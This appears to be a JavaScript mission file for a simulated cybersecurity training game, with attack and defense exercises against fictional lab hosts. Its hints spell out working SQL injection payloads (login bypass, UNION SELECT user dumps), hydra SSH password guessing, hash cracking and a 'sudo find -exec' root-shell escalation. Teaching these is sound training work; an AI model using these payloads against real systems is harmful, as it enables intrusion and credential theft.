import {
  newWorld,
  attacker,
  soc,
  shopHost,
  detectors,
  customers,
  cron,
  opsUser,
  opsSudo,
  mkFlag,
  strong,
  weak,
  PageSite,
} from '../engine/kit.js';
import { md5, sha256, pick, rand } from '../engine/util.js';
import { flagFor } from './helpers.js';
import { FOUNDATIONS } from './packs/foundations.js';
import { ATTACK } from './packs/attack.js';
import { DEFENSE } from './packs/defense.js';
import { NETBASICS } from './packs/netbasics.js';
import { TRAFFIC } from './packs/traffic.js';
import { NETDEFENSE } from './packs/netdefense.js';
import { WIFI } from './packs/wifi.js';
import { SCRIPTING } from './packs/scripting.js';
import { PHISHING } from './packs/phishing.js';
import { PURPLE } from './packs/purple.js';
import { FORENSICS } from './packs/forensics.js';
import { MALWARE } from './packs/malware.js';

/* A mission builds its own small world and lists ordered steps.
   Each step's check(p) reads the Progress object (src/missions/state.js). */

export const MISSIONS = [];
const add = (m) => {
  MISSIONS.push(m);
  return m;
};

/* ================= FOUNDATIONS ================= */
add({
  id: 'term-1',
  track: 'Foundations',
  level: 1,
  time: 8,
  title: 'Find your way around the shell',
  brief: `Every tool in this app runs from a terminal, so start here. You are **learner** on your own TAyriBox machine. Nothing you do on this network touches a real computer.\n\nYou will move between folders, read files, and follow a trail of clues to a flag. A **flag** looks like \`FLAG{...}\`; you hand it in with \`submit\`.`,
  build(w) {
    const flag = (this._flag = flagFor('first-steps'));
    attacker(w, {
      files: {
        '/home/learner/welcome.txt': {
          c: `Welcome to TAyriBox.\n\nStep around with cd and ls. Read files with cat.\nThere is a note for you in the /home/learner/notes folder.\n`,
          owner: 'learner',
        },
        '/home/learner/notes/day1.md': {
          c: `# Day 1\nThe part of the flag you need is kept in a hidden file.\nHidden files start with a dot. Try:  ls -la ~\n`,
          owner: 'learner',
        },
        '/home/learner/.secret': {
          c: `Nice, you found it.\nThe flag is: ${flag}\nHand it in with:  submit ${flag}\n`,
          owner: 'learner',
        },
      },
    });
    return { entry: { host: 'tayri', user: 'learner' } };
  },
  steps: [
    {
      do: 'Print your current folder, then list what is in it.',
      hint: 'pwd shows where you are. ls lists files.',
      check: (p) => p.ran(/\bpwd\b/) && p.ran(/\bls\b/),
    },
    { do: 'Read welcome.txt.', hint: 'cat welcome.txt', check: (p) => p.out(/Welcome to TAyriBox/) },
    {
      do: 'Go into the notes folder and read day1.md.',
      hint: 'cd notes, then cat day1.md',
      check: (p) => p.out(/hidden file/),
    },
    {
      do: 'List hidden files in your home folder and read the hidden one.',
      hint: 'ls -la ~ shows dotfiles. Then cat ~/.secret',
      check: (p) => p.out(/the flag is/i),
    },
    { do: 'Submit the flag.', hint: 'submit FLAG{...}', check: (p) => p.flag(this?._flag) || p.flags.size > 0 },
  ],
});

add({
  id: 'term-2',
  track: 'Foundations',
  level: 1,
  time: 10,
  title: 'Search and sort text like a pro',
  brief: `Security work is mostly reading text: logs, config files, lists. Three tools do most of it:\n\n- **grep** keeps only the lines that match\n- **cut / awk** pull out columns\n- **sort | uniq -c** counts how often something repeats\n\nA web server log is waiting for you. Find out who hit it hardest.`,
  build(w) {
    const flag = (this._flag = flagFor('log-reading'));
    const ips = [
      '198.51.100.14',
      '198.51.100.27',
      '203.0.113.66',
      '198.51.100.14',
      '203.0.113.66',
      '203.0.113.66',
      '198.51.100.63',
      '203.0.113.66',
      '203.0.113.66',
      '198.51.100.14',
    ];
    const log =
      ips
        .map(
          (ip, i) =>
            `${ip} - - [25/Dec/2026:10:${String(10 + i).padStart(2, '0')}:00 +0000] "GET /products HTTP/1.1" 200 812`,
        )
        .join('\n') +
      '\n' +
      `203.0.113.66 - - [25/Dec/2026:10:30:00 +0000] "GET /admin HTTP/1.1" 403 20\n`.repeat(14);
    attacker(w, {
      files: {
        '/home/learner/access.log': { c: log, owner: 'learner' },
        '/home/learner/HINT.txt': {
          c: `The flag is ${flag}\nBut first: which single IP address made the most requests?\nTry:  awk '{print $1}' access.log | sort | uniq -c | sort -rn\n`,
          owner: 'learner',
        },
      },
    });
    return { entry: { host: 'tayri', user: 'learner' } };
  },
  steps: [
    {
      do: 'Count how many lines are in access.log.',
      hint: 'wc -l access.log',
      check: (p) => p.ran(/\bwc\b.*access\.log|access\.log.*\|\s*wc\b/),
    },
    {
      do: 'Show only the lines where someone was blocked with a 403.',
      hint: 'grep " 403 " access.log',
      check: (p) => p.out(/ 403 /, /403/),
    },
    {
      do: 'List every IP address that appears, with a count, busiest first.',
      hint: "awk '{print $1}' access.log | sort | uniq -c | sort -rn",
      check: (p) => p.out(/\d+\s+203\.0\.113\.66/, /uniq|sort/),
    },
    {
      do: 'Read HINT.txt and submit the flag.',
      hint: 'cat HINT.txt, then submit FLAG{...}',
      check: (p) => p.flags.size > 0,
    },
  ],
});

/* ================= RECON (ATTACK) ================= */
add({
  id: 'recon-1',
  track: 'Attack',
  level: 2,
  time: 12,
  title: 'Map a network you were handed',
  brief: `A client gives you one address range and says "tell us what is exposed." This is **reconnaissance**: before you touch anything, you find out what is there.\n\nYou will use **nmap** to find live hosts, then their open ports, then the software on each port. The scope is \`10.10.10.0/24\` only.`,
  build(w) {
    const flag = (this._flag = flagFor('recon'));
    attacker(w);
    shopHost(w, {
      name: 'web01',
      ips: ['10.10.10.20'],
      dns: ['shop.tayri.lab'],
      site: { comment: `scope note: the only flag here is ${flag}`, secret: flag },
    });
    w.addHost({
      name: 'files01',
      ips: ['10.10.10.30'],
      dns: ['files.tayri.lab'],
      role: 'File server',
      services: [
        { name: 'ssh' },
        { name: 'smb', port: 445, product: 'Samba', version: '4.17.12', banner: 'Samba smbd 4.17.12\n' },
      ],
      users: { mira: { pass: strong() } },
    });
    w.addHost({
      name: 'db01',
      ips: ['10.10.10.40'],
      role: 'Database',
      services: [
        { name: 'ssh' },
        { name: 'mysql', port: 3306, product: 'MySQL', version: '8.0.35', bind: '127.0.0.1' },
      ],
    });
    return { entry: { host: 'tayri', user: 'learner' } };
  },
  steps: [
    {
      do: 'Find every live host in 10.10.10.0/24 (a ping sweep, no port scan yet).',
      hint: 'nmap -sn 10.10.10.0/24',
      check: (p) => p.out(/10\.10\.10\.30[\s\S]*10\.10\.10\.40/, /nmap\b.*\s-s[nP]\b/),
    },
    {
      do: 'Scan web01 (10.10.10.20) and identify the software and version on each open port.',
      hint: 'nmap -sV 10.10.10.20',
      check: (p) => p.out(/80\/tcp\s+open[\s\S]*nginx/, /nmap/) && p.out(/OpenSSH/, /nmap/),
    },
    {
      do: 'The database on db01 has MySQL, but is it reachable from outside? Scan port 3306 on 10.10.10.40.',
      hint: 'nmap -p 3306 10.10.10.40 — a service bound to 127.0.0.1 shows closed from the network.',
      check: (p) => p.out(/3306\/tcp\s+(closed|filtered)/, /nmap/),
    },
    {
      do: 'The web shop left a note in its home page source. Fetch the page and read the HTML comment, then submit the flag.',
      hint: 'curl -s http://10.10.10.20/ and look for a line starting with <!--',
      check: (p) => p.flags.size > 0,
    },
  ],
});

/* ================= WEB: SQL INJECTION ================= */
add({
  id: 'web-sqli',
  track: 'Attack',
  level: 3,
  time: 18,
  title: 'Break a login with SQL injection',
  brief: `The Tayri Gear shop builds its database queries by gluing your input straight into the text. That is the classic mistake behind **SQL injection**.\n\nYou will first make the app show you its query by breaking it, then log in as the admin without a password, then read the whole user table. Everything happens against the simulated shop at \`shop.tayri.lab\`.`,
  build(w) {
    const flag = (this._flag = flagFor('sqli'));
    attacker(w);
    this._admin = 'autumn' + pick(['2024', '2025']);
    shopHost(w, {
      site: {
        users: [
          { name: 'admin', pass: this._admin, role: 'admin' },
          { name: 'nora', pass: weak(), role: 'customer' },
        ],
        secret: `Admin area unlocked. ${flag}`,
      },
    });
    customers(w);
    return { entry: { host: 'tayri', user: 'learner' } };
  },
  steps: [
    {
      do: 'Visit the products page with a category, then add a single quote to the category to break the query. Get the app to print a SQL error.',
      hint: `curl -s "http://shop.tayri.lab/products?category=bags'"`,
      check: (p) => p.out(/SQL error/, /curl/),
    },
    {
      do: "Log in as admin without knowing the password. Send user=  admin' -- -  and any password.",
      hint: `curl -s -i -d "user=admin' -- -&pass=x" http://shop.tayri.lab/login  — the -- comments out the password check. A 302 redirect means it worked.`,
      check: (p) => p.out(/Location: \/admin|^HTTP.*302/m, /login/),
    },
    {
      do: 'Dump every user name and password hash through the products page using UNION SELECT.',
      hint: `curl -s "http://shop.tayri.lab/products?category=x' UNION SELECT name,password,role FROM users -- -"`,
      check: (p) => p.out(/[a-f0-9]{32}/, /UNION/i),
    },
    {
      do: 'Crack the admin hash you found (it is MD5) with john and the common wordlist.',
      hint: 'Save the hash to a file: echo "admin:THEHASH" > h.txt  then  john --format=raw-md5 --wordlist=/usr/share/wordlists/common.txt h.txt',
      check: (p) => p.out(new RegExp(p._mission?._admin || 'autumn'), /john|hashcat/) || p.w.data._cracked,
    },
    {
      do: 'Log into the admin area properly with the cracked password and read the flag, then submit it.',
      hint: `curl to /login with the real password, keep the session cookie, then curl /admin with -b "session=..."`,
      check: (p) => p.flags.size > 0,
    },
  ],
});

/* ================= PASSWORD / SSH ================= */
add({
  id: 'creds-1',
  track: 'Attack',
  level: 3,
  time: 16,
  title: 'From a weak password to a shell',
  brief: `People reuse weak passwords. You found a user name, **deploy**, on the web server. Now you will guess the password with **hydra**, log in over SSH, and look around.\n\nThis mission also shows the defender's side of the same event: your guessing will light up the logs. Watch how loud you are.`,
  build(w) {
    const flag = (this._flag = flagFor('ssh-foothold'));
    attacker(w);
    const h = shopHost(w, {
      users: { deploy: { pass: 'dragon2025', groups: ['sudo'], gecos: 'Deploy user' } },
      files: {
        '/home/deploy/user.txt': { c: `${flag}\n`, owner: 'deploy' },
        '/home/deploy/notes.txt': { c: 'reminder: rotate my password, it is far too simple\n', owner: 'deploy' },
      },
    });
    detectors(w);
    customers(w);
    return { entry: { host: 'tayri', user: 'learner' } };
  },
  steps: [
    {
      do: 'Confirm SSH is open on the shop host.',
      hint: 'nmap -p 22 shop.tayri.lab',
      check: (p) => p.out(/22\/tcp\s+open/, /nmap/) || p.out(/22 \(ssh\) open/, /nc /),
    },
    {
      do: 'Guess the password for the user "deploy" over SSH with hydra and the common wordlist.',
      hint: 'hydra -l deploy -P /usr/share/wordlists/common.txt ssh://shop.tayri.lab',
      check: (p) => p.out(/login:\s*deploy\s+password:/, /hydra/),
    },
    {
      do: 'Log in over SSH as deploy with the password you found.',
      hint: 'ssh deploy@shop.tayri.lab — type the password when asked.',
      check: (p) => p.asUser('deploy', /./) && p.cmds.some((c) => c.now?.host === 'web01'),
    },
    {
      do: 'Read user.txt in the deploy home folder and submit the flag.',
      hint: 'cat ~/user.txt once you are logged in',
      check: (p) => p.flags.size > 0,
    },
  ],
});

add({
  id: 'privesc-1',
  track: 'Attack',
  level: 4,
  time: 16,
  title: 'Become root with a sudo mistake',
  brief: `You have a shell as **deploy** on the web server. A normal user, for now. **Privilege escalation** is turning that into full control.\n\nAdministrators often grant sudo too broadly. You will read what deploy is allowed to run as root, spot the mistake, and use it to become root and read the final flag.`,
  build(w) {
    const flag = (this._flag = flagFor('root'));
    attacker(w);
    shopHost(w, {
      users: { deploy: { pass: 'dragon2025', gecos: 'Deploy' } },
      sudoers: ['deploy ALL=(ALL) NOPASSWD: /usr/bin/find'],
      files: {
        '/root/root.txt': {
          c: `${flag}\nGreat work. find can run any command with -exec, so "sudo find" as root is "root shell".\n`,
          owner: 'root',
          mode: 0o600,
        },
      },
    });
    return {
      entry: { host: 'tayri', user: 'learner' },
      autorun: 'ssh deploy@shop.tayri.lab',
      autoAnswers: ['dragon2025'],
    };
  },
  steps: [
    {
      do: 'You are deploy on web01. List what you are allowed to run with sudo.',
      hint: 'sudo -l',
      check: (p) => p.onHost('web01', /sudo -l/) && p.out(/NOPASSWD.*find/, /sudo -l/),
    },
    {
      do: 'deploy can run find as root. find can launch any program with -exec. Use it to get a root shell.',
      hint: 'sudo find . -maxdepth 0 -exec /bin/bash -p \\;',
      check: (p) =>
        p.cmds.some((c) => c.now?.host === 'web01' && c.now?.user === 'root') ||
        p.events(/uid change/, { host: 'web01' }),
    },
    {
      do: 'As root, read /root/root.txt and submit the flag.',
      hint: 'cat /root/root.txt',
      check: (p) => p.flags.size > 0,
    },
  ],
});

/* ================= DEFENSE: HARDENING ================= */
add({
  id: 'def-harden',
  track: 'Defense',
  level: 2,
  time: 16,
  title: 'Lock down an SSH server',
  brief: `You are **ops** on a freshly built server. Right now it lets anyone try to log in as root with a password, and the firewall is off. Your job is to harden it before it goes live.\n\nYou will turn off root SSH login, require keys instead of passwords, turn on the firewall allowing only SSH and HTTPS, and restart the service. A checker on the host verifies each change.`,
  build(w) {
    const flag = (this._flag = flagFor('hardened'));
    soc(w);
    w.addHost({
      name: 'web01',
      ips: ['10.10.10.20', '10.10.20.20'],
      dns: ['shop.tayri.lab'],
      users: { ...opsUser },
      sudoers: opsSudo,
      services: [{ name: 'ssh', root: 'yes', passwords: 'yes' }, { name: 'nginx' }],
      files: {
        '/root/REWARD.txt': {
          c: `When ssh is key-only, root login is off, and ufw allows only 22 and 443, this flag is yours: ${flag}\n`,
          owner: 'root',
          mode: 0o600,
        },
      },
    });
    return { entry: { host: 'soc', user: 'analyst' }, autorun: 'ssh ops@web01' };
  },
  steps: [
    {
      do: 'Log into web01 as ops from your console. Read the current SSH settings.',
      hint: 'ssh ops@web01, then: sudo cat /etc/ssh/sshd_config',
      check: (p) => p.onHost('web01', /sshd_config/) || p.out(/^PermitRootLogin/m),
    },
    {
      do: 'Turn off root login over SSH (set PermitRootLogin to no).',
      hint: `sudo sed -i 's/^PermitRootLogin yes/PermitRootLogin no/' /etc/ssh/sshd_config`,
      check: (p) => p.conf('web01', 'permitrootlogin') === 'no',
    },
    {
      do: 'Require SSH keys: turn PasswordAuthentication off.',
      hint: `sudo sed -i 's/^PasswordAuthentication yes/PasswordAuthentication no/' /etc/ssh/sshd_config`,
      check: (p) => p.conf('web01', 'passwordauthentication') === 'no',
    },
    {
      do: 'Restart SSH so the changes take effect.',
      hint: 'sudo systemctl restart ssh',
      check: (p) => {
        const h = p.host('web01'),
          live = h?.sshConf || {};
        return h?.svc.ssh?.active && live.permitrootlogin === 'no' && live.passwordauthentication === 'no';
      },
    },
    {
      do: 'Set the firewall to deny incoming by default, then allow only 22 and 443, and enable it.',
      hint: 'sudo ufw default deny incoming; sudo ufw allow 22; sudo ufw allow 443; sudo ufw enable',
      check: (p) => {
        const h = p.host('web01');
        return (
          h?.fw.on &&
          h.fw.def === 'deny' &&
          h.fw.rules.some((r) => r.port === '22' && r.act === 'allow') &&
          h.fw.rules.some((r) => r.port === '443' && r.act === 'allow')
        );
      },
    },
    {
      do: 'The host writes the flag once it is hardened. Read /root/REWARD.txt and submit it.',
      hint: 'sudo cat /root/REWARD.txt',
      check: (p) => p.flags.size > 0,
    },
  ],
  verify(w) {
    const h = w.hosts.web01;
    if (
      h?.fw.on &&
      h.fw.def === 'deny' &&
      h.sshConf?.permitrootlogin === 'no' &&
      h.sshConf?.passwordauthentication === 'no' &&
      h.fw.rules.some((r) => r.port === '22') &&
      h.fw.rules.some((r) => r.port === '443')
    ) {
      if (!h.fs.get('/root/REWARD.txt').unlocked) h.fs.get('/root/REWARD.txt').unlocked = true;
    }
  },
});

/* ================= DEFENSE: THREAT HUNTING ================= */
add({
  id: 'def-hunt',
  track: 'Defense',
  level: 3,
  time: 18,
  title: 'Hunt an attacker in the logs',
  brief: `An alert says something is off on the web server. You have the full logs in your **SOC console** and a search language to sift them.\n\nYou will find the attacker's IP by their failed logins, confirm they eventually got in, see what they did, and write the firewall rule that blocks them. The search box uses filters like \`source:auth\`, \`type:ssh_fail\`, \`ip:1.2.3.4\`, and \`| count by ip > 5 in 60s\`.`,
  build(w) {
    const flag = (this._flag = flagFor('hunt'));
    const bad = '203.0.113.66';
    soc(w);
    const h = w.addHost({
      name: 'web01',
      ips: ['10.10.10.20', '10.10.20.20'],
      dns: ['shop.tayri.lab'],
      users: { ...opsUser, deploy: { pass: 'dragon2025', groups: ['sudo'] } },
      sudoers: opsSudo,
      services: [{ name: 'ssh' }, { name: 'nginx' }],
    });
    detectors(w);
    customers(w);
    /* replay a past intrusion into the logs */
    const base = Date.now() - 3600000;
    const good = ['198.51.100.14', '198.51.100.27'];
    for (let i = 0; i < 30; i++)
      w.log(h, 'auth', `sshd[${2000 + i}]: Failed password for deploy from ${bad} port ${30000 + i} ssh2`, {
        ip: bad,
        user: 'deploy',
        type: 'ssh_fail',
        sev: 'low',
        t: base + i * 1500,
      });
    for (const g of good)
      w.log(h, 'auth', `sshd[9${rand(100, 999)}]: Accepted password for nora from ${g} port 40022 ssh2`, {
        ip: g,
        user: 'nora',
        type: 'ssh_ok',
        t: base + 50000,
      });
    w.log(h, 'auth', `sshd[9977]: Accepted password for deploy from ${bad} port 48122 ssh2`, {
      ip: bad,
      user: 'deploy',
      type: 'ssh_ok',
      sev: 'crit',
      t: base + 60000,
    });
    w.log(h, 'proc', `audit: uid change 1000 -> 0 exe=/bin/bash`, {
      type: 'privesc',
      sev: 'high',
      user: 'deploy',
      t: base + 90000,
    });
    w.log(h, 'auth', `useradd[4410]: new user: name=support, uid=0`, {
      ip: bad,
      user: 'support',
      type: 'useradd',
      sev: 'high',
      t: base + 95000,
    });
    this._bad = bad;
    this._flag2 = `FLAG{the-ip-is-${bad}}`;
    h.fs.put('/root/incident-reward.txt', `If you banned ${bad}, here is your flag: ${flag}\n`, {
      owner: 'root',
      mode: 0o600,
    });
    return { entry: { host: 'soc', user: 'analyst' }, siem: true };
  },
  steps: [
    {
      do: 'In the Log Search panel, find the failed SSH logins. Which single IP is responsible for a flood of them? Search: type:ssh_fail | count by ip > 5 in 60s',
      hint: 'Open the Log Search window from the bar. The count query groups by IP and shows which one crosses the threshold.',
      check: (p) => p.marks.foundBadIp,
    },
    {
      do: 'Confirm that same IP eventually logged in successfully. Search: type:ssh_ok ip:203.0.113.66',
      hint: 'A successful login from the same address that was guessing is a breach.',
      check: (p) => p.marks.foundBreach,
    },
    {
      do: 'See what they did after: search for privesc and for a new user being created (type:privesc  and  type:useradd).',
      hint: 'They became root and added a hidden account called support.',
      check: (p) => p.marks.foundPost,
    },
    {
      do: 'Log into web01 as ops and block the attacker IP at the firewall.',
      hint: 'ssh ops@web01, then: sudo ufw deny from 203.0.113.66 ; sudo ufw enable',
      check: (p) =>
        p.banned('web01', '203.0.113.66') ||
        p
          .host('web01')
          ?.fw.rules.some((r) => r.from.includes('203.0.113.66') && (r.act === 'deny' || r.act === 'reject')),
    },
    {
      do: 'Read /root/incident-reward.txt on web01 and submit the flag.',
      hint: 'sudo cat /root/incident-reward.txt',
      check: (p) => p.flags.size > 0,
    },
  ],
  onLogQuery(q, res, p) {
    if (res.groups && res.alerts?.some((a) => a.key === '203.0.113.66' && a.events.some((e) => e.type === 'ssh_fail')))
      p.marks.foundBadIp = true;
    if (
      q &&
      res.hits.some((e) => e.type === 'ssh_ok' && e.ip === '203.0.113.66') &&
      !res.hits.some((e) => e.type === 'ssh_fail')
    )
      p.marks.foundBreach = true;
    if (/privesc/i.test(q) && res.hits.length) p.marks._priv = true;
    if (/useradd|new user/i.test(q) && res.hits.length) p.marks._user = true;
    p.marks.foundPost = p.marks._priv && p.marks._user;
  },
});

/* ================= DEFENSE: WEB FIX ================= */
add({
  id: 'def-webfix',
  track: 'Defense',
  level: 4,
  time: 18,
  title: 'Close the holes in a web app',
  brief: `You met the Tayri Gear shop from the attacker's side. Now you fix it. The app reads its weaknesses from \`/etc/shop/shop.conf\`, and restarting nginx applies the change.\n\nYou will turn off the unsafe query builder (stopping SQL injection), make it escape HTML (stopping stored XSS), check invoice ownership (stopping the data leak), and remove the risky ping tool. A re-check runs the same attacks and must fail.

Log in to fix it with: **ssh ops@shop.tayri.lab** (password **TayriOps-2026**).`,
  build(w) {
    const flag = (this._flag = flagFor('patched'));
    attacker(w);
    const h = shopHost(w, {
      conf: {},
      site: { users: [{ name: 'admin', pass: strong(), role: 'admin' }], secret: `patched build: ${flag}` },
      users: { ...opsUser, ops: { ...opsUser.ops, pass: 'TayriOps-2026' } },
      sudoers: opsSudo,
    });
    h.fs.put(
      '/root/patched-flag.txt',
      `Once SQL injection, stored XSS and the invoice leak are all closed, submit: ${flag}\n`,
      { owner: 'root', mode: 0o600 },
    );
    this._host = h;
    return {
      entry: { host: 'tayri', user: 'learner' },
      note: 'You have both your attacker machine and ops access (ssh ops@shop.tayri.lab) to fix it.',
    };
  },
  steps: [
    {
      do: 'First, prove the hole is real: dump the users table with UNION SELECT through the products page.',
      hint: `curl -s "http://shop.tayri.lab/products?category=x' UNION SELECT name,password,role FROM users -- -"`,
      check: (p) => p.out(/[a-f0-9]{32}/, /UNION/i),
    },
    {
      do: 'Log into the shop host as ops and open /etc/shop/shop.conf.',
      hint: 'ssh ops@shop.tayri.lab, then sudo cat /etc/shop/shop.conf',
      check: (p) => p.onHost('web01', /shop\.conf/) || p.out(/^unsafe_sql/m),
    },
    {
      do: 'Turn off the unsafe query builder: set unsafe_sql to no. Then set escape_html to yes and check_invoice_owner to yes, and ping_tool to off.',
      hint: `Use sed, e.g. sudo sed -i 's/unsafe_sql = yes/unsafe_sql = no/' /etc/shop/shop.conf  (repeat for the others), or edit with: sudo nano /etc/shop/shop.conf`,
      check: (p) => {
        const c = p.host('web01')?.parseConf('/etc/shop/shop.conf') || {};
        return c.unsafe_sql === 'no' && c.escape_html === 'yes' && c.check_invoice_owner === 'yes';
      },
    },
    {
      do: 'Restart nginx so the new settings load.',
      hint: 'sudo systemctl restart nginx',
      check: (p) => {
        const h = p.host('web01');
        return !!h?.svc.nginx?.active && !!h.site && !h.site.vuln.sqli;
      },
    },
    {
      do: 'Run the same UNION SELECT attack again from your attacker machine. It must no longer dump data.',
      hint: `The earlier curl should now return normal rows or nothing, not the users table.`,
      check: (p) => {
        const h = p.host('web01');
        return h?.site && !h.site.vuln.sqli;
      },
    },
    {
      do: 'Read /root/patched-flag.txt and submit the flag.',
      hint: 'sudo cat /root/patched-flag.txt',
      check: (p) => p.flags.size > 0,
    },
  ],
});

[
  ...FOUNDATIONS,
  ...ATTACK,
  ...DEFENSE,
  ...NETBASICS,
  ...TRAFFIC,
  ...NETDEFENSE,
  ...WIFI,
  ...SCRIPTING,
  ...PHISHING,
  ...PURPLE,
  ...FORENSICS,
  ...MALWARE,
].forEach(add);
MISSIONS.sort((a, b) => a.level - b.level); // easiest first inside every category
/* question steps are done once they are answered */
MISSIONS.forEach((m) =>
  m.steps.forEach((s, i) => {
    if (s.ask) s.check = (p) => p.answered.has(i);
  }),
);

/* resolve nested _mission reference for checks that need mission-local data */
/* a step's text may depend on this run's random addresses: it is filled in when the mission is built */
MISSIONS.forEach((m) => {
  const b = m.build.bind(m),
    text = m.steps.map((s) => s.do);
  m.steps.forEach((s) => {
    if (typeof s.do === 'function') s.do = '';
  });
  m.build = (w) => {
    const r = b(w);
    w._mission = m;
    m.steps.forEach((s, i) => {
      if (typeof text[i] === 'function') s.do = text[i].call(m);
    });
    return r;
  };
  m.steps.forEach((s) => {
    const c = s.check;
    s.check = (p) => {
      p._mission = m;
      return c.call(m, p);
    };
  });
});

export const TRACKS = [
  'Foundations',
  'Networking Basics',
  'Traffic Analysis',
  'Attack',
  'Defense',
  'Network Defense',
  'Wireless',
  'Scripting',
  'Phishing',
  'Purple Team',
  'Forensics',
  'Malware Analysis',
];
export const byId = (id) => MISSIONS.find((m) => m.id === id);
void md5;
void sha256;
void cron;
void PageSite;
